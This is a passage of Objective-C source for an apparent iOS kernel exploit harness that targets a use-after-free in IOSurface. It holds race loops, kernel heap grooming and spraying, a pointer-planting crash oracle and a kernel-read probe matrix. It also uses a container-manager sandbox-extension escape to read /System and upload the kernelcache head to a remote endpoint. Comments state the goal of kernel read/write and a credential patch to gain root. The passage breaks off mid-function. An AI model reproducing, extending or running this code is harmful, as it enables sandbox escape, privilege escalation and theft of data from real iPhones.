        if (r2 == KERN_SUCCESS) {
            if (olen2) dumpOut("[uaf][E7] live", out2, olen2);
            for (uint32_t i = 0; i < sc2n; i++)
                EV("[uaf][E7] live scalar[%u]=%#016llx", i, (unsigned long long)sc2[i]);
        }
        dropPort(wp);
        }
    }

    // --- (2) size sweep with the id marker in EVERY qword ---
    {
        IOSurfaceRef_ s = mkSurface();
        uint32_t sid = (s && &IOSurfaceGetID) ? IOSurfaceGetID(s) : 0;
        int sizes[] = {32, 48, 64};
        for (int si = 0; si < 3; si++) {
            @autoreleasepool {
            int sz = sizes[si], nq = sz / 8;
            uint64_t f[16];
            for (int q = 0; q < nq; q++) f[q] = sid ? (uint64_t)(sid + 1) : 0x21;
            mach_port_t wp = newWakePort();
            callSel(c, SEL_REG, in, 24, shape, wp);
            callSel(c, SEL_DEREG, in, 24, 0, wp);
            groomRawFields(f, nq, sz);
            kern_return_t rdup = callSel(c, SEL_REG, in, 24, shape, wp);
            EV("[uaf][E7] sz=%d all-id dup=0x%x (%s)", sz, (uint32_t)rdup, rcName((uint32_t)rdup));
            freeGroom(); dropPort(wp); usleep(2000);
            }
        }
        if (s) CFRelease(s);
    }

    // --- (3) refcnt-decrement probe: how many dereg until the code flips? ---
    for (int trial = 0; trial < 4; trial++) {
        @autoreleasepool {
        static const uint64_t f0v[4] = {1, 2, 3, 0x21};
        uint64_t f[6] = {f0v[trial], MARKER_ID, 0, 0, 0x4141414141414141ull, CANARY_F5};
        mach_port_t wp = newWakePort();
        callSel(c, SEL_REG, in, 24, shape, wp);
        callSel(c, SEL_DEREG, in, 24, 0, wp);
        groomRawFields(f, 6, 24);
        EV("[uaf][E7] refcnt-dec f0=%llu seq:", (unsigned long long)f0v[trial]);
        for (int k = 0; k < 6; k++) {
            kern_return_t rd = callSel(c, SEL_DEREG, in, 24, 0, wp);
            EV("[uaf][E7]   dereg#%d -> 0x%x (%s)", k + 1, (uint32_t)rd, rcName((uint32_t)rd));
            if (rd != KERN_SUCCESS && rd != (kern_return_t)0xE00002C9) break;
        }
        EV("[uaf][E7]   final dup=0x%x", (uint32_t)callSel(c, SEL_REG, in, 24, shape, wp));
        freeGroom(); dropPort(wp); usleep(2000);
        }
    }

    // --- (4) control: zeroed groom vs content groom - identical dup? ---
    for (int variant = 0; variant < 2; variant++) {
        int hits = 0; uint32_t lastDup = 0;
        for (int i = 0; i < 5; i++) {
            @autoreleasepool {
            uint64_t z[6] = {0,0,0,0,0,CANARY_F5};
            uint64_t f2[6] = {0x21, MARKER_ID, MARKER_PTR, MARKER_VAL,
                              0x4141414141414141ull, CANARY_F5};
            mach_port_t wp = newWakePort();
            callSel(c, SEL_REG, in, 24, shape, wp);
            callSel(c, SEL_DEREG, in, 24, 0, wp);
            groomRawFields(variant ? f2 : z, 6, 24);
            kern_return_t rdup = callSel(c, SEL_REG, in, 24, shape, wp);
            if (rdup == KERN_SUCCESS) hits++;
            lastDup = (uint32_t)rdup;
            freeGroom(); dropPort(wp); usleep(2000);
            }
        }
        EV("[uaf][E7] ctrl variant=%s dup==0 hits=%d/5 lastDup=0x%x",
           variant ? "content" : "zero", hits, lastDup);
    }
    IOServiceClose(c);
}

// ---------------------------------------------------------------------------
// KCE - kernelcache evidence.  The bad_query container-query escape (proven on
// THIS device: escape: live=36 read=8 [g=1 flag=0x800000000 part=0 depth=1])
// grants READ on /System.  The IOSurface kext is in the kernelcache; if we can
// pull its header now, the externalMethod table for selectors 17/18/1000 can be
// disassembled OFFLINE - the exact field-layout map the dynamic probes cannot
// reach.  We dump only the header + the first 32 KB (proven enough to locate
// the Mach-O/IM4P structure); the full pull is a follow-up module.
// ---------------------------------------------------------------------------
static int64_t sbxRead(const char *path) {
    // the PROVEN bqX recipe on this device: g=1 (app group), flag=0x800000000,
    // part=0, depth=1.  The class + flags calls are NOT optional - without them
    // get_single_result returns NULL (the -4 the first phase-3 run logged).
    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) return -1;
    typedef void *(*qc)(void);
    typedef void (*qg)(void *, xpc_object_t);
    typedef void (*qp)(void *, uint64_t);
    typedef void (*qd)(void *, const char *);
    typedef void *(*qr)(void *);
    typedef void (*qf)(void *);
    typedef char *(*ct)(void *);
    typedef int64_t (*ce)(const char *);
    qc qcreate = (qc)dlsym(mgr, "container_query_create");
    qg qgids  = (qg)dlsym(mgr, "container_query_set_group_identifiers");
    qp qclass = (qp)dlsym(mgr, "container_query_set_class");
    qp qflags = (qp)dlsym(mgr, "container_query_operation_set_flags");
    qp qpart  = (qp)dlsym(mgr, "container_query_operation_set_part");
    qd qdom   = (qd)dlsym(mgr, "container_query_operation_set_part_domain");
    qr qres   = (qr)dlsym(mgr, "container_query_get_single_result");
    qf qfree  = (qf)dlsym(mgr, "container_query_free");
    ct ctoken = (ct)dlsym(mgr, "container_copy_sandbox_token");
    ce consume= (ce)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!qcreate || !qgids || !qpart || !qdom || !qres || !qfree || !ctoken || !consume) {
        dlclose(mgr); return -2;
    }
    NSString *grp = [NSString stringWithFormat:@"group.%@", [[NSBundle mainBundle] bundleIdentifier]];
    void *q = qcreate();
    if (!q) { dlclose(mgr); return -3; }
    if (qclass) qclass(q, 7);                    // group-container query
    if (qgids)  qgids(q, xpc_string_create(grp.UTF8String));
    if (qflags) qflags(q, 0x800000000ULL);       // the read-extension flag
    qpart(q, 0);
    char dom[512];
    snprintf(dom, sizeof dom, "%s%s", path[0] == '/' ? "../" : "", path);
    qdom(q, dom);
    void *result = qres(q);
    if (!result) { qfree(q); dlclose(mgr); return -4; }
    char *token = ctoken(result);
    if (!token) { qfree(q); dlclose(mgr); return -5; }
    int64_t h = consume(token);
    free(token); qfree(q); dlclose(mgr);
    return h;
}

static void stageKCE(void) {
    EV("[uaf][KCE] === stage KCE: kernelcache evidence via the sandbox escape ===");
    int64_t h = sbxRead("/System/Library/Caches");
    EV("[uaf][KCE] escape handle for /System/Library/Caches -> %lld", (long long)h);
    if (h <= 0) { EV("[uaf][KCE] escape failed (root-owned dir, or path moved on 26.2)"); return; }
    const char *dirs[] = { "/System/Library/Caches/com.apple.kernelcaches",
                           "/System/Library/Caches", NULL };
    for (int di = 0; dirs[di]; di++) {
        DIR *d = opendir(dirs[di]);
        if (!d) { EV("[uaf][KCE] opendir %s -> %s", dirs[di], strerror(errno)); continue; }
        struct dirent *de;
        char found[256] = {0};
        while ((de = readdir(d))) {
            if (de->d_name[0] == '.') continue;
            EV("[uaf][KCE] entry: %s/%s", dirs[di], de->d_name);
            // iOS 26 ships a FILESET kernelcache (uncompressed Mach-O - see the
            // panic's "Fileset Kernelcache UUID"), so the filename is dynamic:
            // kernelcache.<board-config> - take the first kernelcache* hit.
            if (!found[0] && strncmp(de->d_name, "kernelcache", 12) == 0)
                snprintf(found, sizeof found, "%s", de->d_name);
        }
        closedir(d);
        if (!found[0]) continue;
        char kc[512];
        snprintf(kc, sizeof kc, "%s/%s", dirs[di], found);
        struct stat st;
        if (stat(kc, &st) == 0) {
            EV("[uaf][KCE] kernelcache %s size=%lld", kc, (long long)st.st_size);
            FILE *f = fopen(kc, "rb");
            if (f) {
                // dump 4 MB: on 26.2 the image is a raw fileset Mach-O, so the
                // head carries the header + load commands + the start of __TEXT
                size_t want = 4u << 20;
                uint8_t *buf = malloc(want);
                if (buf) {
                    size_t n = fread(buf, 1, want, f);
                    EV("[uaf][KCE] dumping first %zu of %lld bytes", n, (long long)st.st_size);
                    for (size_t o = 0; o + 16 <= n && o < 2048; o += 16) {
                        char line[128]; size_t off = 0;
                        for (int k = 0; k < 16; k++)
                            off += (size_t)snprintf(line + off, sizeof line - off, "%02x", buf[o + k]);
                        EV("[uaf][KCE]   +%#zx %s", o, line);
                    }
                    evLine("=== kernelcache dump begin ===");
                    // POST the head in 2 KB lines (the kce_parse.py archive)
                    for (size_t o = 0; o + 2048 <= n; o += 2048) {
                        char chunk[4200]; size_t co = 0;
                        co += (size_t)snprintf(chunk + co, sizeof chunk - co, "KCE +%zu ", o);
                        for (size_t k = 0; k < 2048; k++)
                            co += (size_t)snprintf(chunk + co, sizeof chunk - co,
                                                   "%02x", buf[o + k]);
                        AvePost([NSString stringWithUTF8String:chunk]);
                        usleep(3000);
                    }
                    EV("[uaf][KCE] kernelcache head delivered");
                    free(buf);
                }
                fclose(f);
            }
        }
        return;   // the fileset dir is authoritative on 26.2
    }
}

// ---------------------------------------------------------------------------
// ModIsurfUAF - the full harness
// ---------------------------------------------------------------------------
NSString *ModIsurfUAF(void) {
    evOpen();
    // if a previous run was killed mid-stage, say so first
    {
        struct stat st;
        if (g_evpath && stat(g_evpath, &st) == 0 && st.st_size > 0) {
            FILE *f = fopen(g_evpath, "r");
            if (f) {
                char buf[512]; fseek(f, -400, SEEK_END); size_t r = fread(buf, 1, sizeof buf - 1, f);
                buf[r] = 0; fclose(f);
                EV("[uaf][X] previous-run tail (crash marker): %s", buf);
            }
        }
    }
    AveSetStatus(@"112477: IOSurfaceRoot registry UAF");
    EV("[uaf] === CVE-2026-112477 IOSurfaceRoot registry UAF (mode 407) ===");

    if (findService() != 0) { if (g_ev) fclose(g_ev); g_ev = NULL;
        return @"112477: no IOSurface service"; }

    int shape = calibrate();
    if (shape < 0) { if (g_ev) fclose(g_ev); g_ev = NULL;
        return @"112477: sel17 async unavailable on this build"; }

    int okB = stageB(shape);
    if (okB < 100) EV("[uaf][B] WARNING: registry stub unstable (%d/120)", okB);

    // measurements first, panic-prone stuff last
    stageF(shape);
    stageE3(shape);
    stageE2(shape);
    stageE4(shape);
    stageE5(shape);
    stageE6(shape);
    stageE7(shape);
    stageG(shape);
    stageH(shape);

    if (okB >= 100) {
        // walk provocation over the race hunt
        gRenderRun = 1;
        pthread_t rth;
        pthread_create(&rth, NULL, renderLoop, NULL);
        EV("[uaf][C] phase 1: V_RACE8 x40");
        for (int i = 0; i < 40; i++) v_race8(shape, i);
        EV("[uaf][C] phase 2: V_BIG x30");
        for (int i = 0; i < 30; i++) v_big(shape, i);
        EV("[uaf][C] phase 3: V_SURFCH x40");
        for (int i = 0; i < 40; i++) v_surfch(shape, i);
        EV("[uaf][C] phase 4: V_DEREG18 x40");
        for (int i = 0; i < 40; i++) v_dereg18(shape, i);
        gRenderRun = 0; pthread_join(rth, NULL);
    } else {
        EV("[uaf][C] SKIP: registry stub unstable (%d/120)", okB);
    }

    // crash oracle LAST (all evidence already logged + on disk)
    if (okB >= 100) stageK(shape);

    // kernelcache evidence - offline force multiplier
    stageKCE();

    if (g_ev) fclose(g_ev); g_ev = NULL;

    if (g_read_echo)
        AveSetStatus(@"112477: KERNEL READ (controlled) - escalate");
    else if (g_read_out)
        AveSetStatus(@"112477: kernel read-shaped hit - inspect dump");
    else if (g_stale_seen)
        AveSetStatus(@"112477: stale-read only - G/H mapping needed");
    else
        AveSetStatus(@"112477: no stale read on 26.2b1");

    return S(@"112477: registry %d/120, stale-read=%d, read-shaped=%d, controlled=%d, "
              @"ptr-words=%d", okB, g_stale_seen, g_read_out, g_read_echo, g_ptr_words);
}

NSString *ModCVE86950(void);
NSString *ModShading5Force(void);
BOOL RootProbe(void);

static void stageK(int shape) {
    EV("[uaf][K] === stage K: deref canary (crash oracle) ===");
    EV("[uaf][K] writing crash-forensics file before firing");
    evLine("=== stage K begin ===");
    io_connect_t c = 0;
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) { EV("[uaf][K] open fail"); return; }
    uint64_t in[3] = {1,2,3};
    for (int slot = 0; slot < 3; slot++) {
        @autoreleasepool {
        uint64_t f[3] = {0x21, MARKER_ID, 0x4141414141410000ull};
        f[slot] = 0xfffffff007044000ull;      // canonical, unmapped kernel-range
        char note[256];
        snprintf(note, sizeof note,
                 "=== stage K: firing slot=%d val=%#016llx (expect panic iff deref) ===",
                 slot, (unsigned long long)f[slot]);
        evLine(note);
        mach_port_t wp = newWakePort();
        callSel(c, SEL_REG, in, 24, shape, wp);
        callSel(c, SEL_DEREG, in, 24, 0, wp);
        groomRawFields(f, 3, 24);
        // flush: let the POST land before the (possible) panic
        L2(@"[uaf][K] slot=%d armed val=%#llx - FIRING",
           slot, (unsigned long long)f[slot]);
        kern_return_t rdup  = callSel(c, SEL_REG,   in, 24, shape, wp);
        kern_return_t rdreg = callSel(c, SEL_DEREG, in, 24, 0,     wp);
        char aft[128];
        snprintf(aft, sizeof aft,
                 "=== stage K: slot=%d SURVIVED dup=0x%x dereg=0x%x ===",
                 slot, (uint32_t)rdup, (uint32_t)rdreg);
        evLine(aft);
        L2(@"[uaf][K] slot=%d survived dup=0x%x dereg=0x%x",
           slot, (uint32_t)rdup, (uint32_t)rdreg);
        if (rdup != (kern_return_t)0xE00002C9) g_stale_seen++;
        freeGroom(); dropPort(wp); usleep(3000);
        }
    }
    evLine("=== stage K complete: no deref observed ===");
    IOServiceClose(c);
}

// ---------------------------------------------------------------------------
// Stage D - walk provocation: a Metal render loop over IOSurfaces, which is
// the racing context the PoC's regression needs (registry churn + surface
// create/destroy at ~60fps).
// ---------------------------------------------------------------------------
static volatile int gRenderRun = 0;
static void *renderLoop(void *arg) {
    (void)arg;
    id dev = MTLCreateSystemDefaultDevice();
    if (!dev) { EV("[uaf][D] no MTL device"); return NULL; }
    EV("[uaf][D] MTL render loop started");
    int frames = 0;
    while (gRenderRun && frames < 200000) {
        IOSurfaceRef_ s = mkSurface();
        if (s) {
            CVPixelBufferRef pb = NULL;
            if (CVPixelBufferCreateWithIOSurface(NULL, (IOSurfaceRef)s, NULL, &pb))
                CFRelease(pb);
            CFRelease(s);
        }
        usleep(16000);
        frames++;
    }
    EV("[uaf][D] render loop done frames=%d", frames);
    return NULL;
}

// ---------------------------------------------------------------------------
// Stage C - seed hunt: the PoC's five race variants against the registry
// ---------------------------------------------------------------------------
static volatile int gSpamRun = 0;
static io_connect_t gSpamConn = 0;
static volatile int gSpamShape = 1;
static volatile uint64_t gSpamCount = 0;

static void *spamReg(void *arg) {
    (void)arg;
    io_connect_t c = gSpamConn; int shape = gSpamShape;
    mach_port_t wp = newWakePort();
    uint64_t in[3] = {1,2,3};
    while (gSpamRun) { callSel(c, SEL_REG, in, 24, shape, wp); gSpamCount++; }
    dropPort(wp); return NULL;
}
static void spawnSpam(pthread_t *th, int n, io_connect_t c, int shape) {
    gSpamRun = 1; gSpamConn = c; gSpamShape = shape; gSpamCount = 0;
    for (int i = 0; i < n; i++) pthread_create(&th[i], NULL, spamReg, NULL);
}
static void stopSpam(pthread_t *th, int n) {
    gSpamRun = 0;
    for (int i = 0; i < n; i++) pthread_join(th[i], NULL);
    EV("[uaf] spam count=%llu", (unsigned long long)gSpamCount);
}

static void v_race8(int shape, int iter) {
    io_connect_t cs[8]; int have[8]; uint64_t in[3] = {1,2,3};
    for (int i = 0; i < 8; i++) {
        have[i] = (IOServiceOpen(gSvc, mach_task_self(), 0, &cs[i]) == KERN_SUCCESS);
        if (have[i]) callSel(cs[i], SEL_REG, in, 24, shape, MACH_PORT_NULL);
        else cs[i] = 0;
    }
    pthread_t th[16];
    spawnSpam(th, 16, have[0] ? cs[0] : 0, shape);
    for (int r = 0; r < 3; r++)
        for (int i = 0; i < 8; i++) {
            int j = (i * 5 + r * 3) % 8;
            if (have[j]) { IOServiceClose(cs[j]); have[j] = 0; }
            usleep(20 + (iter % 10) * 7);
        }
    stopSpam(th, 16);
    for (int i = 0; i < 8; i++) if (have[i]) IOServiceClose(cs[i]);
}

static void v_big(int shape, int iter) {
    IOSurfaceRef_ surf[64]; const int N = 64;
    for (int i = 0; i < N; i++) surf[i] = mkSurface();
    io_connect_t cs[8]; int have[8]; uint64_t in[3] = {1,2,3};
    for (int i = 0; i < 8; i++) {
        have[i] = (IOServiceOpen(gSvc, mach_task_self(), 0, &cs[i]) == KERN_SUCCESS);
        if (have[i]) callSel(cs[i], SEL_REG, in, 24, shape, MACH_PORT_NULL);
        else cs[i] = 0;
    }
    pthread_t th[12];
    spawnSpam(th, 12, have[0] ? cs[0] : 0, shape);
    for (int i = 7; i >= 0; i--) { if (have[i]) { IOServiceClose(cs[i]); have[i] = 0; } usleep(30); }
    for (int i = 0; i < N; i++) if (surf[i]) CFRelease(surf[i]);
    stopSpam(th, 12);
    for (int i = 0; i < 8; i++) if (have[i]) IOServiceClose(cs[i]);
    (void)iter;
}

static void v_surfch(int shape, int iter) {
    io_connect_t c = 0; mach_port_t wp = newWakePort(); uint64_t in[3] = {1,2,3};
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) { dropPort(wp); return; }
    callSel(c, SEL_REG, in, 24, shape, wp);
    pthread_t th[4];
    spawnSpam(th, 4, c, shape);
    for (int i = 0; i < 8; i++) {
        IOSurfaceRef_ s = mkSurface();
        if (s) CFRelease(s);
    }
    usleep(200 + (iter % 30) * 25);
    IOServiceClose(c);
    usleep(400); stopSpam(th, 4);
    dropPort(wp);
}

static void v_dereg18(int shape, int iter) {
    io_connect_t c = 0; mach_port_t wp = newWakePort(); uint64_t in[3] = {1,2,3};
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) { dropPort(wp); return; }
    callSel(c, SEL_REG, in, 24, shape, wp);
    pthread_t th[4];
    spawnSpam(th, 4, c, shape);
    for (int i = 0; i < 40 + (iter % 20); i++)
        callSel(c, SEL_DEREG, in, 24, 0, wp);
    usleep(300); stopSpam(th, 4);
    IOServiceClose(c); dropPort(wp);
}
// ---------------------------------------------------------------------------
// Stage G - THE kernel READ hunt.  Every output shape the async dup might
// accept, on the stale entry (after groom) AND on a live entry as baseline,
// with correct SDK types.  A 0x0 with non-empty output = kernel READ.  Output
// carrying our markers = CONTROLLED read.  Pointer-like words = kernel heap
// leak, i.e. the fake-object primitive's missing half.
// ---------------------------------------------------------------------------
struct gshape { const char *name; int inSz; int structOut; int scalarOut; int sync; };
static const struct gshape GV[] = {
    {"async in24 no-out",       24,   0,  0, 0},   // the PoC's proved hit
    {"async in24 struct8",      24,   8,  0, 0},
    {"async in24 struct16",     24,  16,  0, 0},
    {"async in24 struct24",     24,  24,  0, 0},
    {"async in24 struct32",     24,  32,  0, 0},
    {"async in24 struct48",     24,  48,  0, 0},
    {"async in24 struct64",     24,  64,  0, 0},
    {"async in24 struct96",     24,  96,  0, 0},
    {"async in24 struct128",    24, 128,  0, 0},
    {"async in24 scalar1",      24,   0,  1, 0},
    {"async in24 scalar4",      24,   0,  4, 0},
    {"async in24 scalar16",     24,   0, 16, 0},
    {"async in24 scalar4+st64", 24,  64,  4, 0},
    {"async in8 struct64",       8,  64,  0, 0},
    {"async in16 struct64",     16,  64,  0, 0},
    {"async in0 struct64",       0,  64,  0, 0},
    {"sync  in24 no-out",       24,   0,  0, 1},
    {"sync  in24 struct64",     24,  64,  0, 1},
    {"sync  in24 scalar4",      24,   0,  4, 1},
    {"sync  in24 struct64+sc4", 24,  64,  4, 1},
};
static const int NGV = (int)(sizeof GV / sizeof GV[0]);

static void stageG(int shape) {
    EV("[uaf][G] === stage G: dup out-shape matrix - the kernel READ hunt ===");
    io_connect_t c = 0;
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) { EV("[uaf][G] open fail"); return; }
    uint64_t in[3] = {1,2,3};
    for (int v = 0; v < NGV; v++) {
        const struct gshape *V = &GV[v];
        for (int iter = 0; iter < 2; iter++) {
            @autoreleasepool {
            mach_port_t wp = newWakePort();
            // stale + groom
            callSel(c, SEL_REG, in, 24, shape, wp);
            callSel(c, SEL_DEREG, in, 24, 0, wp);
            uint64_t f[6] = {0x21, MARKER_ID, MARKER_PTR, MARKER_VAL,
                             0x4141414141414141ull, CANARY_F5};
            groomRawFields(f, 6, 24);
            uint8_t out[256]; memset(out, 0xCC, sizeof(out));
            size_t olen = (size_t)V->structOut;
            uint64_t sc[16]; uint32_t scn = (uint32_t)V->scalarOut;
            kern_return_t r;
            if (V->sync) r = callSyncFull(c, SEL_REG, in, (size_t)V->inSz,
                                          V->structOut ? out : NULL, &olen,
                                          V->scalarOut ? sc : NULL, &scn);
            else         r = callAsyncFull(c, SEL_REG, wp, in, (size_t)V->inSz,
                                          V->structOut ? out : NULL, &olen,
                                          V->scalarOut ? sc : NULL, &scn);
            int echoes = (r == KERN_SUCCESS && V->structOut) ? scanOut(V->name, out, olen) : 0;
            if (r == KERN_SUCCESS && (olen || scn)) {
                g_read_out++;
                EV("[uaf][G] %-22s STALE rc=0 olen=%zu scn=%u echoes=%d",
                   V->name, olen, scn, echoes);
                if (olen) dumpOut(V->name, out, olen);
                for (uint32_t i = 0; i < scn; i++)
                    EV("[uaf][G] %s scalar[%u]=%#016llx", V->name, i,
                       (unsigned long long)sc[i]);
                if (echoes) { g_read_echo += echoes;
                    EV("[uaf][G] %s CONTROLLED READ (%d marker echoes)", V->name, echoes); }
            } else {
                EV("[uaf][G] %-22s STALE rc=0x%x (%s) olen=%zu scn=%u",
                   V->name, (uint32_t)r, rcName((uint32_t)r), olen, scn);
            }
            if (r != (kern_return_t)0xE00002C9) g_stale_seen++;
            freeGroom();
            // live baseline with the same shape
            uint8_t out2[256]; memset(out2, 0xCC, sizeof(out2));
            size_t olen2 = (size_t)V->structOut;
            uint64_t sc2[16]; uint32_t sc2n = (uint32_t)V->scalarOut;
            kern_return_t r2;
            callSel(c, SEL_REG, in, 24, shape, wp);
            if (V->sync) r2 = callSyncFull(c, SEL_REG, in, (size_t)V->inSz,
                                          V->structOut ? out2 : NULL, &olen2,
                                          V->scalarOut ? sc2 : NULL, &sc2n);
            else         r2 = callAsyncFull(c, SEL_REG, wp, in, (size_t)V->inSz,
                                          V->structOut ? out2 : NULL, &olen2,
                                          V->scalarOut ? sc2 : NULL, &sc2n);
            EV("[uaf][G] %-22s LIVE  rc=0x%x (%s) olen=%zu scn=%u",
               V->name, (uint32_t)r2, rcName((uint32_t)r2), olen2, sc2n);
            if (r2 == KERN_SUCCESS && olen2) {
                int e2 = scanOut(V->name, out2, olen2);
                if (e2) { EV("[uaf][G] %s LIVE echoes=%d (entry echoes by default!)", V->name, e2); dumpOut(V->name, out2, olen2); }
            }
            dropPort(wp);
            usleep(1500);
            }
        }
    }
    EV("[uaf][G] done: read-shaped hits=%d controlled=%d ptr-words=%d",
       g_read_out, g_read_echo, g_ptr_words);
    IOServiceClose(c);
}

// ---------------------------------------------------------------------------
// Stage H - input-qword mapping: which input qword is the registry id, and
// which input sizes the shape check accepts.
// ---------------------------------------------------------------------------
static void stageH(int shape) {
    EV("[uaf][H] === stage H: input-qword mapping ===");
    io_connect_t c = 0;
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) { EV("[uaf][H] open fail"); return; }
    uint64_t vals[] = {1, 2, 3, 4, 7, 0x1122334455667788ull, CANARY_F5, 0x21, 0};
    int nv = (int)(sizeof vals / sizeof vals[0]);
    // which qword of the DUP call carries the id
    for (int q = 0; q < 3; q++) {
        for (int vi = 0; vi < nv; vi++) {
            @autoreleasepool {
            uint64_t in[3] = {1, 2, 3};
            in[q] = vals[vi];
            mach_port_t wp = newWakePort();
            callSel(c, SEL_REG, in, 24, shape, wp);
            callSel(c, SEL_DEREG, in, 24, 0, wp);
            uint64_t f[6] = {0x21, MARKER_ID, 0, 0, 0x4141414141414141ull, CANARY_F5};
            groomRawFields(f, 6, 24);
            kern_return_t r = callSel(c, SEL_REG, in, 24, shape, wp);
            if (r != (kern_return_t)0xE00002C9) {
                EV("[uaf][H] q%d=%#llx dup=0x%x (%s) <-- non-baseline",
                   q, (unsigned long long)vals[vi], (uint32_t)r, rcName((uint32_t)r));
                g_stale_seen++;
            } else {
                EV("[uaf][H] q%d=%#llx dup=0x%x", q, (unsigned long long)vals[vi], (uint32_t)r);
            }
            freeGroom(); dropPort(wp); usleep(2000);
            }
        }
    }
    // input size acceptance on the dup path
    int sizes[] = {0, 8, 16, 24, 32, 48};
    for (int si = 0; si < (int)(sizeof sizes / sizeof sizes[0]); si++) {
        @autoreleasepool {
        uint64_t in[3] = {1, 2, 3};
        mach_port_t wp = newWakePort();
        callSel(c, SEL_REG, in, 24, shape, wp);
        callSel(c, SEL_DEREG, in, 24, 0, wp);
        groomRawFields((uint64_t[]){0x21, MARKER_ID, 0, 0, 0x4141414141414141ull, CANARY_F5},
                       6, sizes[si] ? sizes[si] : 24);
        kern_return_t r = callSel(c, SEL_REG, in, (size_t)sizes[si], shape, wp);
        EV("[uaf][H] inSz=%d dup=0x%x (%s)", sizes[si], (uint32_t)r, rcName((uint32_t)r));
        if (r != (kern_return_t)0xE00002C9) g_stale_seen++;
        freeGroom(); dropPort(wp); usleep(2000);
        }
    }
    IOServiceClose(c);
}

// ---------------------------------------------------------------------------
// Phase 2 - the user-client lifetime UAF that the device panic PROVED.
// panic-full-2026-11-20-184853.0002.ips: com.apple.iokit.IOSurface(393.2.9) in
// the backtrace, esr=0x96000005 data abort, far=0x8 (NULL+8), reached from
// sel17 dispatch while V_BIG closed 8 user clients under 12 spam threads.
// The PoC's registry stale-read does NOT reproduce on 26.2b1 (G: every out
// shape = BadArgument; E2 10/10 at every size = a plain re-insert; K1 0/10) -
// so the exploitable object is the USER CLIENT itself (or the IOSurface it
// holds), freed by racing IOServiceClose against in-flight externalMethod.
//
// This phase makes that crash CONTROLLED:
//   U  crash-resumable units (rs112477.state on disk: a panic = reboot, the
//      next launch resumes at the unit that died)
//   R  the reclaim groom: mach OOL messages of calibrated size, canary-filled,
//      sent AFTER the free window while the racing call is still in flight.
//      A panic whose far/registers carry our canary = the freed user-client
//      slot is attacker-controlled -> fake user client -> kernel R/W ->
//      ucred patch = uid 0.
//   KCE (kernelcache header) is dumped FIRST every launch - the phase-1 panic
//      ate it, so nothing that can panic runs before it.
// ---------------------------------------------------------------------------
static const int P2_SIZES[] = { 64, 96, 128, 160, 192, 224, 256, 320, 384, 448, 512 };
static const int P2_NSZ = (int)(sizeof P2_SIZES / sizeof P2_SIZES[0]);

// ---- the OOL groom: kernel kalloc(size) copies that hold our canary --------
static mach_port_t gSprayPort[128];
static int gSprayN = 0;

static void oolFree(void) {
    for (int i = 0; i < gSprayN; i++) {
        mach_port_destroy(mach_task_self(), gSprayPort[i]);   // releases the queue too
    }
    gSprayN = 0;
}

// holdGroom: async sel17 calls whose input carries the canary and whose
// wakeports are NEVER destroyed - the kernel keeps the 24-byte input copy
// alive in kalloc.24 while the reply sits in the queue.  This is a content-
// and size-controlled kernel spray that cannot fail the way a complex mach
// message can, and kalloc.24 is exactly the zone the panic's faulting
// pointer lives in (registry entry / small request structs).
static mach_port_t gHoldPorts[512];
static uint64_t gHoldIds[512];
static int gHoldN = 0;

static void holdFree(void) {
    for (int i = 0; i < gHoldN; i++) dropPort(gHoldPorts[i]);
    gHoldN = 0;
}

static int holdGroom(int n, uint32_t tag) {
    holdFree();
    if (n > 200) n = 200;
    if (!gGroomConn && IOServiceOpen(gSvc, mach_task_self(), 0, &gGroomConn) != KERN_SUCCESS) {
        gGroomConn = 0; return 0;
    }
    uint64_t ref = 0xA1B2C3D4E5F60708ull;
    int bad = 0;
    for (int i = 0; i < n && gHoldN < 512; i++) {
        mach_port_t wp = newWakePort();
        if (!wp) break;
        // UNIQUE id per call: with one id all 64 inserts past the first return
        // 0xC9 (already registered) - only the first survives (0 held on the
        // next round, exactly what the 21.11 device run showed)
        uint64_t id = 0xC0FFEE5A00000000ull | (0x24ull << 16) | ((tag * 1024 + (uint32_t)i) & 0xffff);
        uint64_t in[3] = { id, 0x1122334455667788ull, CANARY_F5 };
        kern_return_t r = IOConnectCallAsyncMethod(gGroomConn, SEL_REG, wp, &ref, 1,
                                                   NULL, 0, in, 24, NULL, NULL, NULL, NULL);
        if (r != KERN_SUCCESS) {
            if (bad < 3) EV("[uaf][P2] holdGroom i=%d id=%#llx -> %#x", i,
                            (unsigned long long)id, (uint32_t)r);
            bad++;
            dropPort(wp);
            continue;
        }
        gHoldPorts[gHoldN] = wp;
        gHoldIds[gHoldN] = id;
        gHoldN++;
    }
    return gHoldN;
}

// surface groom: controlled-size kernel allocations (the IOSurface kext
// allocates per-surface objects sized by the properties).  The canary variant
// adds an OSData property payload, so the kernel copies OUR bytes at a size we
// pick - the only content+size-calibrated groom available without complex
// mach messages (which iOS sandbox rejects here: MACH_SEND_TOO_LARGE).
static void *gSurfs[256];
static int gSurfN = 0;
static void surfGroomFree(void) {
    for (int i = 0; i < gSurfN; i++) if (gSurfs[i]) CFRelease(gSurfs[i]);
    gSurfN = 0;
}
static IOSurfaceRef_ mkSurfaceProp(size_t propSz, uint32_t tag) {
    int w = 64, h = 4, bpe = 4, pf = 0x42475241;
    CFNumberRef W = CFNumberCreate(NULL, kCFNumberIntType, &w);
    CFNumberRef H = CFNumberCreate(NULL, kCFNumberIntType, &h);
    CFNumberRef B = CFNumberCreate(NULL, kCFNumberIntType, &bpe);
    CFNumberRef P = CFNumberCreate(NULL, kCFNumberIntType, &pf);
    uint8_t *can = calloc(1, propSz ? propSz : 8);
    uint64_t *q = (uint64_t *)can;
    for (size_t k = 0; k < propSz / 8; k++)
        q[k] = 0xC0FFEE5A00000000ull | (((uint64_t)(0x50) & 0xffff) << 16) | tag;
    CFDataRef cd = CFDataCreate(NULL, can, (CFIndex)propSz);
    CFRelease(can ? NULL : NULL);
    free(can);
    const void *vk[5] = { CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
                          CFSTR("IOSurfaceBytesPerElement"), CFSTR("IOSurfacePixelFormat"),
                          CFSTR("RSGroom") };
    const void *vv[5] = { W, H, B, P, cd };
    CFDictionaryRef d = CFDictionaryCreate(NULL, vk, vv, 5,
